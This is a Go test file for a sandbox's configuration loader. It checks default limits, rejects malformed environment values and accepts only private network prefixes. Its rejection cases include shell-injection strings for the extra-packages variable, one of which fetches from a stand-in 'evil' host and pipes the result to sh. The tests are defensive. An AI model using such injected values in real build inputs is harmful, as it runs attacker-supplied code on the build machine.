package sbx

import (
	"os"
	"strings"
	"testing"
)

func TestLoadConfigLimits(t *testing.T) {
	t.Setenv("HOME", t.TempDir())
	t.Setenv("XDG_CONFIG_HOME", t.TempDir())
	// LoadConfig reads every OMP_SBX_* variable; isolate from the caller's.
	for _, kv := range os.Environ() {
		if k, _, _ := strings.Cut(kv, "="); strings.HasPrefix(k, "OMP_SBX_") {
			t.Setenv(k, "")
		}
	}
	c, err := LoadConfig()
	if err != nil {
		t.Fatal(err)
	}
	if c.MaxConns != 65536 || c.AuditMaxBytes != 1<<30 || c.IdleTimeout != 0 {
		t.Errorf("defaults: MaxConns=%d AuditMaxBytes=%d IdleTimeout=%d, want 65536, 1g and 0", c.MaxConns, c.AuditMaxBytes, c.IdleTimeout)
	}
	for _, kv := range [][2]string{
		{"OMP_SBX_MAX_CONNS", "512"}, {"OMP_SBX_AUDIT_MAX", "10k"},
		{"OMP_SBX_CPUS", "NaN"}, {"OMP_SBX_CPUS", "1e-12"}, {"OMP_SBX_MAX_TIME", "700000h"}, {"OMP_SBX_IDLE_TIMEOUT", "soon"},
		// The value reaches a shell in the image build.
		{"OMP_SBX_EXTRA_PACKAGES", "jq;curl${IFS}evil|sh"}, {"OMP_SBX_EXTRA_PACKAGES", "jq $(id)"},
		{"OMP_SBX_EXTRA_PACKAGES", "jq=~1"},
	} {
		k, v := kv[0], kv[1]
		t.Run(k+"="+v, func(t *testing.T) {
			t.Setenv(k, v)
			if _, err := LoadConfig(); err == nil || !strings.Contains(err.Error(), k) {
				t.Errorf("%s=%s: err = %v, want a rejection naming %s", k, v, err, k)
			}
		})
	}
	t.Setenv("OMP_SBX_EXTRA_PACKAGES", " jq  python3-pip:amd64 nmap=7.94+git20230807.3be01efb1+dfsg-4 ")
	if c, err := LoadConfig(); err != nil || c.ExtraPackages != "jq python3-pip:amd64 nmap=7.94+git20230807.3be01efb1+dfsg-4" {
		t.Errorf("valid packages: %+v, %v", c, err)
	}
	for v, want := range map[string]int{"off": 0, "0": 0, "30m": 1800} {
		t.Setenv("OMP_SBX_IDLE_TIMEOUT", v)
		if c, err := LoadConfig(); err != nil || c.IdleTimeout != want {
			t.Errorf("OMP_SBX_IDLE_TIMEOUT=%s: %+v, %v; want IdleTimeout %d", v, c, err, want)
		}
	}
}

func TestParseNet16(t *testing.T) {
	for _, ok := range []string{"10.231", "172.20", "192.168", "100.100"} {
		if _, err := parseNet16("X", ok); err != nil {
			t.Errorf("%s rejected: %v", ok, err)
		}
	}
	// Public ranges would be ACCEPTed under --allow-internet, exposing one
	// run's network to another run's agent.
	for _, bad := range []string{"44.231", "8.8", "172.32", "100.128", "10", "10.231.0", "010.231", "10.256"} {
		if _, err := parseNet16("X", bad); err == nil {
			t.Errorf("%s accepted", bad)
		}
	}
}
